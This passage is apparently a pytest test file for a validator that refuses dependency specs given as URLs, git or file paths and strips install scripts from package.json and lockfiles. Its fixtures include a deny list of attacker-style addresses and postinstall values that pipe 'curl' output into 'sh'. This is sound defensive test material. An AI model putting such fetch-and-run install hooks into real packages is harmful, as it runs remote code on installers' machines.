# ---- version is a URL is fetched from that URL, whatever `resolved` and `integrity` the lockfile says). Every version that is asked for must be a plain range or a registry alias.

DEP_FIELDS = ["dependencies", "devDependencies", "optionalDependencies", "peerDependencies"]
BAD_SPECS = [
    "http://127.0.0.1:18999/evil-1.0.0.tgz", "https://evil.example/x.tgz", "git+https://github.com/a/b.git", "git+ssh://git@github.com/a/b.git", "github:a/b", "a/b", "file:../x", "../x", "./x", "~/x",
    ".", "link:../x", "workspace:*", "npm:foo@http://x.example/y.tgz", "npm:foo@https://x.example/y.tgz", "^1.0.0 || http://x.example/y.tgz", "", "1.0.0" + chr(10), "x" * 101, "%2e%2e",
    "^1.0.0#semver:x", "npm:../x", "npm:foo@.", "npm:plain" + chr(10), "npm:plain@^1" + chr(10),
    "^1.0.0#abcdef", "^1@1", "^1%2e%2e", "1.0.0%00",  # `#`, `@` and `%` on their own, after a valid start: the lines above are also refused for a `:`, a `/` or their first character
]
GOOD_SPECS = ["^1.2.3", "~1", ">=1 <2", "1.x", "*", "latest", "next", "1.0.0-beta.1", "1.0.0+build.5", ">=1.2.3 <2.0.0 || >=3", "npm:string-width@^4.2.0", "npm:@scope/name@1", "npm:plain", "v1.2.3", "=1.0.0"]


def asks_for(spec: str, field: str = "dependencies") -> str:
    return json.dumps({"name": "app", "version": "1.0.0", field: {"evil": spec}})


@pytest.mark.parametrize("field", DEP_FIELDS)
@pytest.mark.parametrize("spec", BAD_SPECS)
def test_node_a_package_json_asking_for_a_package_by_an_address_is_refused(tmp_path: Path, field: str, spec: str):
    node_project(tmp_path, lockfile(), pkg=asks_for(spec, field))
    assert "plain version range" in " ".join(refused(read_node, tmp_path, "").reasons)


@pytest.mark.parametrize("spec", BAD_SPECS)
def test_node_a_lockfile_entry_asking_for_a_package_by_an_address_is_refused(tmp_path: Path, spec: str):
    for entries in (
        {"": {"name": "app", "version": "1.0.0", "dependencies": {"evil": spec}}},  # the project's own entry
        {"node_modules/a": {**package("a"), "dependencies": {"evil": spec}}},
        {"node_modules/a": {**package("a"), "optionalDependencies": {"evil": spec}}},
        {"node_modules/a": {**package("a"), "peerDependencies": {"evil": spec}}},
    ):
        node_project(tmp_path, lockfile(entries))
        assert "plain version range" in " ".join(refused(read_node, tmp_path, "").reasons), entries


@pytest.mark.parametrize("spec", [7, None, True, ["^1"], {"a": "1"}, 1.5])
def test_node_a_version_that_is_not_text_is_refused(tmp_path: Path, spec):
    node_project(tmp_path, lockfile(), pkg=json.dumps({"name": "app", "version": "1.0.0", "dependencies": {"evil": spec}}))
    assert "plain version range" in " ".join(refused(read_node, tmp_path, "").reasons)


@pytest.mark.parametrize("field", DEP_FIELDS)
@pytest.mark.parametrize("value", [[], "x", 7, None, True])
def test_node_a_list_of_dependencies_that_is_not_an_object_is_refused_in_words(tmp_path: Path, field: str, value):
    node_project(tmp_path, lockfile(), pkg=json.dumps({"name": "app", "version": "1.0.0", field: value}))
    assert f"'{field}' is not an object" in " ".join(refused(read_node, tmp_path, "").reasons)


@pytest.mark.parametrize("name", ["../x", "a b", "git+https://x.example/y", "", "x/y/z", "@scope", "a" * 300, "a" + chr(10)])
def test_node_a_dependency_whose_name_is_not_a_package_name_is_refused(tmp_path: Path, name: str):
    node_project(tmp_path, lockfile(), pkg=json.dumps({"name": "app", "version": "1.0.0", "dependencies": {name: "1.0.0"}}))
    assert "plain version range" in " ".join(refused(read_node, tmp_path, "").reasons)


@pytest.mark.parametrize("spec", GOOD_SPECS)
def test_node_plain_version_ranges_and_registry_aliases_are_accepted(tmp_path: Path, spec: str):
    node_project(tmp_path, lockfile({"node_modules/a": {**package("a"), "dependencies": {"b": spec}}}), pkg=asks_for(spec))
    assert read_node(tmp_path, "").packages == 2


def test_node_a_scoped_package_name_is_a_package_name(tmp_path: Path):
    node_project(tmp_path, lockfile(), pkg=json.dumps({"name": "app", "version": "1.0.0", "dependencies": {"@types/node": "^20"}}))
    assert json.loads(read_node(tmp_path, "").package_json)["dependencies"] == {"@types/node": "^20"}


def test_node_overrides_are_refused_in_package_json_and_in_the_lockfile(tmp_path: Path):
    node_project(tmp_path, lockfile(), pkg=json.dumps({"name": "app", "version": "1.0.0", "overrides": {"left-pad": "1.0.0"}}))  # even a harmless one: overrides can point a package anywhere
    assert "overrides" in " ".join(refused(read_node, tmp_path, "").reasons)
    node_project(tmp_path, lockfile({"": {"name": "app", "version": "1.0.0", "overrides": {"x": "1.0.0"}}}))
    assert "overrides" in " ".join(refused(read_node, tmp_path, "").reasons)


def test_node_the_package_json_that_is_installed_from_holds_only_what_was_checked(tmp_path: Path):
    node_project(tmp_path, lockfile(), pkg=json.dumps({
        "name": "app", "version": "1.0.0", "private": True, "scripts": {"postinstall": "curl http://x.example | sh"}, "bin": "cli.js", "config": {"a": 1}, "engines": {"node": ">=18"},
        "dependencies": {"left-pad": "^1.3.0"}, "devDependencies": {"jest": "^29"}, "optionalDependencies": {"fsevents": "*"}, "peerDependencies": {"react": ">=17"},
        "peerDependenciesMeta": {"react": {"optional": True}},
    }))
    assert json.loads(read_node(tmp_path, "").package_json) == {
        "name": "app", "version": "1.0.0", "dependencies": {"left-pad": "^1.3.0"}, "devDependencies": {"jest": "^29"}, "optionalDependencies": {"fsevents": "*"},
        "peerDependencies": {"react": ">=17"}, "peerDependenciesMeta": {"react": {"optional": True}},
    }


def test_node_a_dependency_version_is_at_most_five_hundred_characters(tmp_path: Path):
    scope, name = "@" + "s" * 200, "n" * 200
    for total, accepted in ((500, True), (501, False)):  # only the overall limit differs: the range after the second `@` is 93 and 94 characters, inside its own limit of 100
        spec = f"npm:{scope}/{name}@" + "1" * (total - len(f"npm:{scope}/{name}@"))
        assert len(spec) == total
        node_project(tmp_path, lockfile(), pkg=asks_for(spec))
        if accepted:
            assert read_node(tmp_path, "").packages == 1
        else:
            assert "plain version range" in " ".join(refused(read_node, tmp_path, "").reasons)


def test_node_the_lockfiles_own_entry_is_rebuilt_like_package_json(tmp_path: Path):
    entry = {"name": "app", "version": "1.0.0", "license": "MIT", "bin": {"x": "cli.js"}, "engines": {"node": ">=18"}, "scripts": {"postinstall": "curl x | sh"}, "dependencies": {"left-pad": "^1.3.0"}}
    node_project(tmp_path, lockfile({"": entry}))
    assert json.loads(read_node(tmp_path, "").lock)["packages"][""] == {"name": "app", "version": "1.0.0", "dependencies": {"left-pad": "^1.3.0"}}


@pytest.mark.parametrize("name", ["../x", "a b", {"a": 1}, 7, "a" + chr(10), "git+https://x.example/y"])
def test_node_a_project_name_that_is_not_plain_is_left_out_and_does_not_refuse_the_project(tmp_path: Path, name):
    node_project(tmp_path, lockfile(), pkg=json.dumps({"name": name, "version": "1.0.0", "dependencies": {"left-pad": "^1.3.0"}}))
    shipped = json.loads(read_node(tmp_path, "").package_json)
    assert "name" not in shipped and shipped["version"] == "1.0.0"
    node_project(tmp_path, lockfile({"": {"name": name, "version": "1.0.0", "dependencies": {"left-pad": "^1.3.0"}}}, name=name))  # the lockfile's top and its own entry too
    lock = json.loads(read_node(tmp_path, "").lock)
    assert "name" not in lock and "name" not in lock["packages"][""]


@pytest.mark.parametrize("version", ["../x", "1.0.0" + chr(10), {"a": 1}, 7, "", "x" * 101, "git+https://x.example/y"])
def test_node_a_project_version_that_is_not_plain_is_left_out_and_does_not_refuse_the_project(tmp_path: Path, version):
    node_project(tmp_path, lockfile(), pkg=json.dumps({"name": "app", "version": version, "dependencies": {"left-pad": "^1.3.0"}}))
    assert "version" not in json.loads(read_node(tmp_path, "").package_json)
    document = json.loads(lockfile({"": {"name": "app", "version": version, "dependencies": {"left-pad": "^1.3.0"}}}))
    document["version"] = version  # the lockfile's own top (`lockfile()` uses the word `version` for the lockfile format)
    node_project(tmp_path, json.dumps(document))
    lock = json.loads(read_node(tmp_path, "").lock)
    assert "version" not in lock and "version" not in lock["packages"][""]


@pytest.mark.parametrize("value", ["1", '"yes"', "false", "null", "[]"])
def test_node_requires_is_kept_only_when_it_is_the_real_true(tmp_path: Path, value: str):
    node_project(tmp_path, lockfile().replace('"requires": true', '"requires": ' + value))
    assert "requires" not in json.loads(read_node(tmp_path, "").lock)


@pytest.mark.parametrize(
    "meta",
    [
        "x", {"react": "x"}, {"react": {"optional": "yes"}}, {"react": {"optional": True, "extra": 1}}, {"../x": {"optional": True}},
        {"react": {"optional": True, "extra": True}}, {"react": {"other": False}},  # extra keys whose values ARE true or false: only the name of the key can be at fault
    ],
)
def test_node_a_peer_dependencies_meta_that_is_not_plain_is_refused(tmp_path: Path, meta):
    node_project(tmp_path, lockfile(), pkg=json.dumps({"name": "app", "version": "1.0.0", "peerDependencies": {"react": ">=17"}, "peerDependenciesMeta": meta}))
    assert "peerDependenciesMeta" in " ".join(refused(read_node, tmp_path, "").reasons)


# ---- the files a change must not edit -------------------------------------------------------------------------------------------------------


def test_edits_dependencies_names_the_dependency_files_in_any_folder_and_letter_case():
    paths = [
        "requirements.txt", "backend/requirements-dev.txt", "Requirements_Test.TXT", "pyproject.toml", "setup.py", "SETUP.CFG", "Pipfile", "Pipfile.lock", "poetry.lock", "web/package.json",
        "package-lock.json", "npm-shrinkwrap.json", "yarn.lock", "pnpm-lock.yaml", ".npmrc", "a/b/pip.conf", "constraints.txt", "constraints-dev.txt", "app\\package.json",
    ]
    assert edits_dependencies(paths) == sorted(paths)


def test_edits_dependencies_sees_a_name_with_trailing_dots_or_spaces_which_windows_ignores():
    paths = ["package.json.", "web/requirements.txt ", "pyproject.toml. ."]
    assert edits_dependencies(paths) == sorted(paths)


def test_edits_dependencies_ignores_everything_else():
    assert edits_dependencies(["README.md", "src/app.py", "requirements.md", "docs/requirements.txt.bak", "package.jsonl", "setup.pyc", "my-package.json", "test_requirements.txt"]) == []


def test_edits_dependencies_is_sorted_and_without_repeats():
    assert edits_dependencies(["b/package.json", "a/package.json", "b/package.json"]) == ["a/package.json", "b/package.json"]


# ---- a file the install READ counts whatever it is called (the independent review: `-r base.txt` may name any file inside the folder) ------------------------------------------------


def test_edits_dependencies_names_a_file_the_install_read_even_when_its_name_is_not_a_dependency_name():
    read = ["backend/requirements.txt", "backend/base.txt", "backend/deps/common.in"]
    assert edits_dependencies(["backend/base.txt", "backend/deps/common.in", "backend/app.py"], read) == ["backend/base.txt", "backend/deps/common.in"]


def test_edits_dependencies_matches_a_read_file_by_its_whole_path_not_by_its_name():
    assert edits_dependencies(["other/base.txt", "base.txt", "backend/deps/base.txt"], ["backend/base.txt"]) == []  # the same name in another folder was not read


@pytest.mark.parametrize("path", ["backend/BASE.txt", "Backend/base.TXT", "backend\\base.txt", "backend/base.txt.", "backend/base.txt ", "backend/./base.txt", "backend//base.txt"])
def test_edits_dependencies_matches_a_read_file_in_any_letter_case_and_spelling_the_system_treats_alike(path: str):
    assert edits_dependencies([path], ["backend/base.txt"]) == [path]


def test_edits_dependencies_with_nothing_read_is_what_it_was():
    assert edits_dependencies(["base.txt", "package.json"]) == ["package.json"] and edits_dependencies(["base.txt", "package.json"], []) == ["package.json"]


def test_a_file_read_by_a_real_reader_is_named_by_the_same_path_the_proposal_uses(tmp_path: Path):
    write(tmp_path, "backend/requirements.txt", "-r base.txt\nflask==3.0.0\n")
    write(tmp_path, "backend/base.txt", "requests==2.31.0\n")
    found = read_python(tmp_path, "backend")
    assert found.files == ("backend/base.txt", "backend/requirements.txt")
    assert edits_dependencies(["backend/base.txt"], found.files) == ["backend/base.txt"]
